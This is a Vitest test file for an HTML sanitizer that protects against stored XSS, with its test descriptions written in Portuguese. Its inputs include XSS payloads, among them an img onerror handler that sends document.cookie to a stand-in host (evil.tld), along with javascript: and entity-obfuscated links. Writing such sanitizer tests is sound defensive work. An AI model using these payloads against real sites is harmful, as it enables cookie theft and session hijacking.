import { describe, it, expect } from 'vitest';
import {
  sanitizeRichHtml,
  sanitizeNullableRichHtml,
  sanitizeStructureHtml,
} from '../sanitize-html';

describe('sanitizeRichHtml (Proteção contra Stored XSS)', () => {
  it('preserva tags editoriais legítimas (p, strong, em, u, ul, li, a, br)', () => {
    const input =
      '<p style="text-align: center;"><strong>Título</strong> e <em>subtítulo</em> com <a href="https://exemplo.org/doc">link</a>.<br/>Linha 2</p>';
    expect(sanitizeRichHtml(input)).toBe(input);
  });

  it('remove tags <script>, <iframe>, <svg>, <object>, <embed> e <form> com seus conteúdos', () => {
    const input =
      '<p>Texto seguro</p><script>alert(document.cookie)</script><iframe src="https://evil.tld"></iframe><svg onload="alert(1)"><circle/></svg><form action="/roubar"><input/></form>';
    expect(sanitizeRichHtml(input)).toBe('<p>Texto seguro</p>');
  });

  it('remove atributos de eventos inline (onerror, onload, onclick, onmouseover) em tags permitidas', () => {
    const input =
      '<p onclick="steal()"><img src="x" onerror="fetch(\'https://evil.tld/?c=\'+document.cookie)" alt="foto" /></p>';
    const output = sanitizeRichHtml(input);
    expect(output).not.toContain('onclick');
    expect(output).not.toContain('onerror');
    expect(output).toContain('<img src="x" alt="foto" />');
  });

  it('remove links e imagens com protocolos javascript:, vbscript: ou data:text/html (inclusive ofuscados com entidades HTML)', () => {
    const input =
      '<a href="javascript:alert(1)">Clique 1</a><a href="&#x6a;avascript:alert(2)">Clique 2</a><a href="data:text/html,<script>alert(3)</script>">Clique 3</a>';
    const output = sanitizeRichHtml(input);
    expect(output).not.toContain('javascript');
    expect(output).not.toContain('data:text/html');
    expect(output).toBe('<a>Clique 1</a><a>Clique 2</a><a>Clique 3</a>');
  });

  it('remove expressões CSS perigosas em atributos style', () => {
    const input = '<p style="background:url(javascript:alert(1))">Texto</p>';
    const output = sanitizeRichHtml(input);
    expect(output).toBe('<p>Texto</p>');
  });

  it('sanitizeNullableRichHtml retorna null para entradas vazias ou apenas compostas por payloads maliciosos', () => {
    expect(sanitizeNullableRichHtml(null)).toBeNull();
    expect(sanitizeNullableRichHtml('   ')).toBeNull();
    expect(sanitizeNullableRichHtml('<script>alert(1)</script>')).toBeNull();
    expect(sanitizeNullableRichHtml('<p>Biografia</p><script>evil()</script>')).toBe('<p>Biografia</p>');
  });

  it('sanitizeStructureHtml higieniza recursivamente objetos e arrays de seções', () => {
    const sections = [
      {
        id: 'sec-1',
        type: 'rich-text',
        title: 'Seção <script>evil()</script>',
        body: '<p>Conteúdo</p><img src=x onerror=alert(1)>',
        nested: {
          link: 'javascript:alert(1)',
        },
      },
    ];
    const cleaned = sanitizeStructureHtml(sections);
    expect(cleaned[0].title).toBe('Seção ');
    expect(cleaned[0].body).toBe('<p>Conteúdo</p><img src=x>');
    expect(cleaned[0].nested.link).not.toContain('javascript:');
  });
});
